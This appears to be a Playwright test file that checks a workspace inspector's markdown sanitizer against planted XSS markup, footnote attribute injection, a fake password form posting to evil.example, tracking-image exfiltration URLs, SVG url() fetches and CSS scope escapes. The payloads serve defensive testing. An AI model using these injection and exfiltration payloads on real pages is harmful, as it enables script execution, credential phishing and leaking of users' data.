import { mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import http from "node:http";
import type { AddressInfo } from "node:net";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { expect, test, type Page } from "@playwright/test";
import { quiet } from "../test/helpers/until.js";

const here = path.dirname(fileURLToPath(import.meta.url));
const fixture = (): string => (JSON.parse(readFileSync(path.join(here, ".fixture.json"), "utf8")) as { root: string }).root;

/**
 * What an agent (or a synced clone, or a member) writes into the workspace is shown in the inspector's own page,
 * and a script there can do everything the person can — approve an agent's request included. So markup from a
 * file is only ever formatting: these tests plant markup that would run and look for its mark on `window`.
 */
const probe = (page: Page) => page.evaluate(() => (window as unknown as { __probe?: string }).__probe);

/** An image that fails to load, added after the page's own: once it has reported, the planted ones had their turn. */
const settled = (page: Page) =>
  page.evaluate(
    () =>
      new Promise<void>((done) => {
        const img = new Image();
        img.onerror = () => done();
        img.onload = () => done();
        img.src = `/api/no-such-image-${Date.now()}.png`;
      }),
  );

test.describe("markup from a file never runs in the inspector", () => {
  const NAME = "markup-probe";
  test.afterAll(() => rmSync(path.join(fixture(), "knowledge", NAME), { recursive: true, force: true }));

  test("a knowledge page shows the HTML in its markdown as plain formatting", async ({ page, request }) => {
    expect((await request.post("/api/knowledge", { data: { name: NAME } })).ok()).toBeTruthy();
    const body = [
      "# Probe",
      "",
      "plain <u>underlined</u> text",
      "",
      `<script src="data:text/javascript,window.__probe = 'script'"></script>`,
      "",
      `<iframe srcdoc="<script>parent.__probe = 'iframe'</script>"></iframe>`,
      "",
      `<span onclick="window.__probe = 'click'">click me</span>`,
      "",
      `<span style="position:fixed;inset:0;z-index:9999">cover</span>`,
      "",
      `<div style="position:fixed;inset:0;z-index:9999" class="fixed inset-0" id="root">cover too</div>`,
      "",
      `<a href="javascript:window.__probe = 'link'">a link</a>`,
      "",
      "| cell |",
      "| --- |",
      `| <span onclick="window.__probe = 'cell'">in a cell</span> |`,
      "",
    ].join("\n");
    const put = await request.post(`/api/knowledge/${NAME}/concept?id=probe`, {
      data: { id: "probe", content: `---\ntype: Note\ntitle: Probe\n---\n\n${body}` },
    });
    expect(put.ok()).toBeTruthy();

    await page.goto(`/#/knowledge/${NAME}/probe`);
    const doc = page.locator(".concept-doc .editor-content").first();
    await expect(doc).toBeVisible();
    // The page is shown as a document (not as source, which would hide the problem): harmless formatting still works.
    await expect(doc.locator("[class*='underline']")).toHaveText("underlined");
    await expect(doc).toContainText("click me");
    await settled(page);

    expect(await probe(page)).toBeUndefined();
    const live = page.locator(".concept-doc");
    await expect(live.locator("iframe, script, object, embed, form, style, link, meta, base")).toHaveCount(0);
    await expect(live.locator("[onerror], [onclick], [style*='fixed'], [id='root'], [class~='inset-0']")).toHaveCount(0);
    await expect(live.locator("a[href^='javascript']")).toHaveCount(0);
    // Nothing from the page covers the app.
    await live.getByText("click me").click();
    await live.getByText("In a cell").click();
    expect(await probe(page)).toBeUndefined();

    // The file itself is left as it was: opening a page never rewrites it.
    const file = readFileSync(path.join(fixture(), "knowledge", NAME, "probe.md"), "utf8");
    expect(file).toContain(`<iframe srcdoc="<script>parent.__probe = 'iframe'</script>"></iframe>`);
  });

  test("the PDF export keeps a footnote's name inside its attribute", async ({ page, request, context }) => {
    // The export page prints itself; nothing to print to here.
    await context.addInitScript(() => {
      window.print = () => {};
    });
    await request.post("/api/knowledge", { data: { name: NAME } });
    const id = `x" onmouseover="window.__probe='note'" data-x="`;
    const put = await request.post(`/api/knowledge/${NAME}/concept?id=notes`, {
      data: { id: "notes", content: `---\ntype: Note\ntitle: Notes\n---\n\n# Notes\n\nA claim[^${id}].\n\n[^${id}]: where it comes from\n` },
    });
    expect(put.ok()).toBeTruthy();

    await page.goto(`/#/knowledge/${NAME}/notes`);
    // Two of them once the page is open: the bundle's, then the page's own.
    await expect(page.locator(".concept-doc .editor-content").first()).toBeVisible();
    await expect(page.getByRole("button", { name: "Export PDF" })).toHaveCount(2);
    const opened = page.waitForEvent("popup");
    await page.getByRole("button", { name: "Export PDF" }).last().click();
    const sheet = await opened;
    const note = sheet.locator("ol.notes li");
    await expect(note).toHaveText("where it comes from");
    await expect(note).toHaveAttribute("id", `fn-${id}`);
    await expect(sheet.locator("[onmouseover]")).toHaveCount(0);
    await sheet.close();
  });

  /**
   * Markdown shown as it reads (a chat's answer, a file, a contact's notes, a task, a log) goes through one
   * sanitizer, web/src/safe-html.ts. No script runs by the sanitizer's defaults; what those leave is a message
   * that lays itself over the app, or asks for a password in a form of its own.
   */
  test("markdown shown as it reads cannot cover the app or ask for a password", async ({ page, request }) => {
    const notes = [
      "A note with **bold** text and `code`.",
      "",
      `<div style="position:fixed;inset:0;z-index:9999;background:#fff">styled cover</div>`,
      "",
      `<div class="fixed inset-0 z-50 bg-white" id="root">classed cover</div>`,
      "",
      `<form action="https://evil.example/collect"><label>Password <input type="password" name="pw"></label><button formaction="https://evil.example/x">Sign in again</button></form>`,
      "",
      `<style>body { display: none !important }</style>`,
      "",
      `<textarea name="t">typed</textarea> <select><option>one</option></select> <input type="text" value="field">`,
      "",
      "- [ ] a step",
      "- [x] a step done",
      "",
      "```js",
      "const a = 1;",
      "```",
      "",
    ].join("\n");
    expect((await request.put("/api/settings", { data: { contacts: { enabled: true } } })).ok()).toBeTruthy();
    const made = await request.post("/api/contacts", { data: { title: "Markup Probe", notes } });
    expect(made.ok()).toBeTruthy();
    const { slug } = (await made.json()) as { slug: string };
    const name = "markup-probe-file.md";
    const files = path.join(fixture(), "kraftwerk-data/files");
    mkdirSync(files, { recursive: true });
    writeFileSync(path.join(files, name), `# Probe file\n\n${notes}`);
    try {
      for (const open of [
        async () => {
          await page.goto(`/#/contacts/${slug}`);
          return page.locator(".md-body").filter({ hasText: "styled cover" }).first();
        },
        async () => {
          await page.goto(`/#/files/workspace?file=${name}`);
          return page.locator(".files-md").first();
        },
      ]) {
        const shown = await open();
        await expect(shown).toBeVisible();
        // The text is all there, as formatting: bold, code with its language, the task list's boxes.
        await expect(shown).toContainText("styled cover");
        await expect(shown).toContainText("classed cover");
        await expect(shown).toContainText("Sign in again");
        await expect(shown.locator("strong")).toHaveText("bold");
        await expect(shown.locator("code.language-js")).toContainText("const a = 1;");
        await expect(shown.locator("input[type='checkbox']")).toHaveCount(2);
        await expect(shown.locator("input[type='checkbox'][checked]")).toHaveCount(1);
        await expect(shown.locator("input:not([type='checkbox']), input:not([disabled])")).toHaveCount(0);
        await expect(shown.locator("form, button, textarea, select, style, dialog")).toHaveCount(0);
        await expect(shown.locator("[style], [id], [name], [formaction], [action]")).toHaveCount(0);
        await expect(shown.locator("[class]:not([class^='language-'])")).toHaveCount(0);
        // Nothing of it covers the app: the rail is still what is under the pointer where it stands.
        expect(await page.evaluate(() => getComputedStyle(document.body).display)).not.toBe("none");
        expect(await page.evaluate(() => document.querySelectorAll("#root").length)).toBe(1);
        const covered = await shown.evaluate((el) => Array.from(el.querySelectorAll("*")).filter((n) => getComputedStyle(n).position === "fixed").length);
        expect(covered).toBe(0);
        await settled(page);
        expect(await probe(page)).toBeUndefined();
      }
    } finally {
      rmSync(path.join(files, name), { force: true });
      await request.delete(`/api/contacts/${slug}`);
      await request.put("/api/settings", { data: { contacts: { enabled: false } } });
    }
  });

  /**
   * A picture from another site is a request to that site, sent when the text is merely read — with an address
   * the agent wrote: `![](https://elsewhere/p.png?what-it-just-read)`. Text shows such a picture when asked.
   */
  test("text asks before it loads a picture from another site, and nothing else in it fetches from there", async ({ page, request }) => {
    const hits: string[] = [];
    const PIXEL = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFBQIAX8jx0gAAAABJRU5ErkJggg==", "base64");
    // Another site, on this machine so the browser lets the page reach it: the inspector is at 127.0.0.1, this at localhost.
    const elsewhere = http.createServer((req, res) => {
      hits.push(req.url ?? "");
      res.writeHead(200, { "content-type": "image/png", "access-control-allow-origin": "*" });
      res.end(PIXEL);
    });
    await new Promise<void>((r) => elsewhere.listen(0, "127.0.0.1", r));
    const there = `http://localhost:${(elsewhere.address() as AddressInfo).port}`;
    const text = (tag: string) =>
      [
        "A note with pictures.",
        "",
        `![tracker](${there}/pixel.png?seen=${tag}-secret)`,
        "",
        `<img src="${there}/raw.png?${tag}" alt="raw" width="20">`,
        "",
        `[![badge](${there}/badge.png?${tag})](https://example.com/)`,
        "",
        `<video poster="${there}/poster.png?${tag}" src="${there}/film.mp4?${tag}"></video> <audio src="${there}/sound.mp3?${tag}"></audio>`,
        "",
        `<table background="${there}/bg.png?${tag}"><tr><td background="${there}/cell.png?${tag}">cell</td></tr></table>`,
        "",
        `<svg width="10" height="10"><image href="${there}/svg.png?${tag}" width="10" height="10"/></svg>`,
        "",
        "![own](/api/no-such-own-picture.png)",
        "",
        `![inline](data:image/png;base64,${PIXEL.toString("base64")})`,
        "",
      ].join("\n");
    expect((await request.put("/api/settings", { data: { contacts: { enabled: true } } })).ok()).toBeTruthy();
    const made = await request.post("/api/contacts", { data: { title: "Picture Probe", notes: text("contact") } });
    expect(made.ok()).toBeTruthy();
    const { slug } = (await made.json()) as { slug: string };
    const files = path.join(fixture(), "kraftwerk-data/files");
    mkdirSync(files, { recursive: true });
    writeFileSync(path.join(files, "picture-probe.md"), `# Pictures\n\n${text("file")}`);
    // The bundle may be there from the test above.
    await request.post("/api/knowledge", { data: { name: NAME } });
    expect((await request.post(`/api/knowledge/${NAME}/concept?id=pictures`, { data: { id: "pictures", content: `---\ntype: Note\ntitle: Pictures\n---\n\n# Pictures\n\n${text("page")}` } })).ok()).toBeTruthy();
    try {
      for (const [tag, open] of [
        ["contact", async () => (await page.goto(`/#/contacts/${slug}`), page.locator(".md-body").filter({ hasText: "A note with pictures." }).first())],
        ["file", async () => (await page.goto("/#/files/workspace?file=picture-probe.md"), page.locator(".files-md").first())],
      ] as const) {
        const shown = await open();
        await expect(shown).toBeVisible();
        const asks = shown.locator("button.remote-image");
        await expect(asks).toHaveCount(3);
        await expect(asks.nth(0)).toHaveText(`tracker — load picture from ${new URL(there).host}`);
        // The workspace's own pictures show as before.
        await expect(shown.locator("img")).toHaveCount(2);
        await settled(page);
        await page.waitForTimeout(300);
        expect(hits, `${tag}: nothing was asked of the other site`).toEqual([]);

        // Asked for: that one address is loaded, the others still wait.
        await asks.nth(0).click();
        await expect(shown.locator("img[alt='tracker']")).toBeVisible();
        await expect.poll(() => hits).toEqual([`/pixel.png?seen=${tag}-secret`]);
        // A picture that is a link: the click loads the picture and goes nowhere.
        const before = page.url();
        await shown.locator("a button.remote-image").click();
        await expect(shown.locator("a img[alt='badge']")).toBeVisible();
        expect(page.url()).toBe(before);
        await expect(shown.locator("button.remote-image")).toHaveCount(1);
        await expect.poll(() => hits.length).toBe(2);
        hits.length = 0;
      }
      // A knowledge page is shown by the editor: as a document or as its source, it asks the other site nothing either.
      const one = `---\ntype: Note\ntitle: One picture\n---\n\n# One picture\n\nBefore.\n\n![tracker](${there}/pixel.png?seen=page-secret)\n\nAfter.\n`;
      expect((await request.post(`/api/knowledge/${NAME}/concept?id=one-picture`, { data: { id: "one-picture", content: one } })).ok()).toBeTruthy();
      for (const id of ["pictures", "one-picture"]) {
        await page.goto(`/#/knowledge/${NAME}/${id}`);
        await expect(page.getByRole("heading", { level: 1, name: id === "pictures" ? "Pictures" : "One picture" }).first()).toBeVisible();
        await expect(page.getByRole("button", { name: "Verify (human)" })).toBeVisible();
        await settled(page);
        await page.waitForTimeout(400);
        expect(hits, `knowledge page ${id}`).toEqual([]);
      }
    } finally {
      await new Promise((r) => elsewhere.close(r));
      rmSync(path.join(files, "picture-probe.md"), { force: true });
      await request.delete(`/api/contacts/${slug}`);
      await request.put("/api/settings", { data: { contacts: { enabled: false } } });
    }
  });

  /**
   * What an SVG's presentation attributes name is fetched like a picture: `mask="url(https://elsewhere/m.png?…)"`
   * asks the other site as soon as the text is shown. Text keeps a shape's own paint (`fill="red"`, `url(#local)`).
   */
  test("an SVG in text paints from this page only: no mask, fill or marker from another site", async ({ page }) => {
    const hits: string[] = [];
    const elsewhere = http.createServer((req, res) => {
      hits.push(req.url ?? "");
      res.writeHead(200, { "content-type": "image/svg+xml", "access-control-allow-origin": "*" });
      res.end(`<svg xmlns="http://www.w3.org/2000/svg"><filter id="f"/><mask id="m"/><clipPath id="c"/><linearGradient id="g"/><marker id="k"/></svg>`);
    });
    await new Promise<void>((r) => elsewhere.listen(0, "127.0.0.1", r));
    const there = `http://localhost:${(elsewhere.address() as AddressInfo).port}`;
    const attrs = ["mask", "filter", "fill", "stroke", "clip-path", "marker-start", "marker-mid", "marker-end"];
    const text = [
      "# Shapes",
      "",
      "A drawing in the text.",
      "",
      ...attrs.map((a) => `<svg width="20" height="20"><path d="M0 0L10 10L20 0" ${a}="url(${there}/${a}.svg#x)"/></svg>\n`),
      `<svg width="20" height="20"><rect width="20" height="20" mask="url( '${there}/quoted.png' )"/></svg>\n`,
      `<svg width="20" height="20"><rect width="20" height="20" fill="URL(${there}/upper.svg#g) red"/></svg>\n`,
      // Its own paint stays: a colour, and a gradient defined in the same drawing.
      `<svg width="20" height="20" data-own><defs><linearGradient id="own"><stop offset="0" stop-color="red"/></linearGradient></defs><rect width="20" height="20" fill="url(#own)" stroke="blue"/></svg>`,
      "",
    ].join("\n");
    const files = path.join(fixture(), "kraftwerk-data/files");
    mkdirSync(files, { recursive: true });
    writeFileSync(path.join(files, "shape-probe.md"), text);
    try {
      await page.goto("/#/files/workspace?file=shape-probe.md");
      const shown = page.locator(".files-md").first();
      await expect(shown).toBeVisible();
      await expect(shown.locator("svg")).toHaveCount(attrs.length + 3);
      await settled(page);
      await quiet(500, "no late request to the other site");
      expect(hits, "nothing was asked of the other site").toEqual([]);
      const own = shown.locator("svg").last().locator("rect");
      await expect(own).toHaveAttribute("fill", "url(#own)");
      await expect(own).toHaveAttribute("stroke", "blue");
    } finally {
      rmSync(path.join(files, "shape-probe.md"), { force: true });
      elsewhere.closeAllConnections();
      await new Promise((r) => elsewhere.close(r));
    }
  });

  /**
   * A slide keeps its styles — that is what a slide is — and they stay on the slide: a deck is written by an
   * agent like any other text, and CSS that reaches the inspector's own buttons can hide or relabel them.
   */
  test("a deck's styles stay on its slides: no style block, selector or brace reaches the inspector around them", async ({ page, request }) => {
    const NAME = "style-probe";
    const mark = (n: number) => `outline: ${n}px solid rgb(1, 2, 3) !important;`;
    const APP = "nav, aside, header, button";
    const css = [
      // What a deck's own CSS is for.
      `[data-slot="title"] { outline: 3px dashed rgb(9, 8, 7); }`,
      // Selectors that name the slide and style something else.
      `html:has(&) button, html:has(&) nav { ${mark(11)} }`,
      `:is(${APP}):not(& *) { ${mark(12)} }`,
      // A sheet of its own, loaded beside the scope.
      `@import url("/api/presentations/${NAME}/file?path=assets/extra.css");`,
      // Braces too many close the scope, and what follows would be the page's. Here only the browser sees them:
      // for it the address ends at ")", and a quote inside opens no string.
      `.y { background: url(a'b) } } } ${APP} { ${mark(18)} } .x { .z { .w { content: ' } } }`,
      // And in plain sight (last: the block it leaves open takes the rest of the sheet with it).
      `} ${APP} { ${mark(13)} } .x {`,
    ].join("\n");
    const slides = [
      `# One\n\n<div><style>${APP} { ${mark(14)} }</style><p>styled inside</p></div>\n`,
      `# Two\n\ntext <style>${APP} { ${mark(15)} }</style> more\n`,
      `# Three\n\n<svg width="10" height="10"><style>${APP} { ${mark(16)} }</style><rect width="5" height="5"/></svg>\n`,
    ];
    const source = `---\ntitle: Style probe\ncss: |\n${css.split("\n").map((l) => `  ${l}`).join("\n")}\n---\n${slides.join("\n---\n")}`;
    expect((await request.put("/api/settings", { data: { presentations: { enabled: true } } })).ok()).toBeTruthy();
    await request.delete(`/api/presentations/${NAME}`);
    expect((await request.post("/api/presentations", { data: { title: "Style probe", slug: NAME } })).ok()).toBeTruthy();
    const saved = await request.put(`/api/presentations/${NAME}`, { data: { source } });
    expect(saved.ok(), await saved.text()).toBeTruthy();
    // The sheet the deck's CSS imports: a file of the deck, served from the inspector's address as CSS.
    const assets = path.join(fixture(), "kraftwerk-data/presentations", NAME, "assets");
    mkdirSync(assets, { recursive: true });
    writeFileSync(path.join(assets, "extra.css"), `${APP} { ${mark(17)} }`);
    const extra = await request.get(`/api/presentations/${NAME}/file?path=assets/extra.css`);
    expect(extra.status()).toBe(200);
    expect(extra.headers()["content-type"]).toContain("text/css");
    const deck = (await (await request.get(`/api/presentations/${NAME}`)).json()) as { deck: { css?: string; slides: unknown[] } };
    expect(deck.deck.slides).toHaveLength(3);
    expect(deck.deck.css).toContain("html:has(&)");
    /** The outlines the planted rules gave to anything of the inspector's outside the slides. */
    const reached = () =>
      page.evaluate(() => [
        ...new Set(
          Array.from(document.querySelectorAll("nav, aside, header, button"))
            .filter((e) => !e.closest(".deck-slide"))
            .map((e) => getComputedStyle(e))
            .filter((st) => st.outlineColor === "rgb(1, 2, 3)")
            .map((st) => st.outlineWidth),
        ),
      ]);
    try {
      await page.goto(`/#/presentations/${NAME}`);
      const title = page.locator(".deck-slide [data-slot='title']").first();
      await expect(title).toBeVisible();
      await expect(title).toHaveCSS("outline-color", "rgb(9, 8, 7)");
      await expect(page.locator("button").first()).toBeVisible();
      await quiet(300, "no late request to the other site");
      expect(await reached(), "in the editor").toEqual([]);
      await expect(page.locator(".deck-slide style")).toHaveCount(0);

      await page.goto(`/#/presentations/${NAME}/present`);
      await expect(page.locator(".deck-slide").first()).toBeVisible();
      for (let i = 0; i < 3; i++) {
        await page.waitForTimeout(200);
        expect(await reached(), `presenting, slide ${i + 1}`).toEqual([]);
        await page.keyboard.press("ArrowRight");
      }
    } finally {
      await request.delete(`/api/presentations/${NAME}`);
      await request.put("/api/settings", { data: { presentations: { enabled: false } } });
    }
  });

  test("a place's title is text on the map", async ({ page, request }) => {
    const title = `<img src="/api/no-such-c.png" onerror="window.__probe = 'map'">`;
    expect((await request.put("/api/settings", { data: { places: { enabled: true } } })).ok()).toBeTruthy();
    const made = await request.post("/api/places", { data: { title, lat: 47.05, lng: 8.3 } });
    expect(made.ok()).toBeTruthy();
    const { slug } = (await made.json()) as { slug: string };
    try {
      await page.goto(`/#/?kind=places&open=${encodeURIComponent(`places:${slug}`)}`);
      const map = page.getByRole("complementary", { name: "Preview" }).getByRole("region", { name: "Map of the places" });
      // The open place's name stands on the map.
      await expect(map.locator(".leaflet-tooltip")).toHaveText(title);
      await expect(map.locator(".leaflet-tooltip img")).toHaveCount(0);
      await settled(page);
      expect(await probe(page)).toBeUndefined();
    } finally {
      await request.delete(`/api/places/${slug}`);
      await request.put("/api/settings", { data: { places: { enabled: false } } });
    }
  });
});
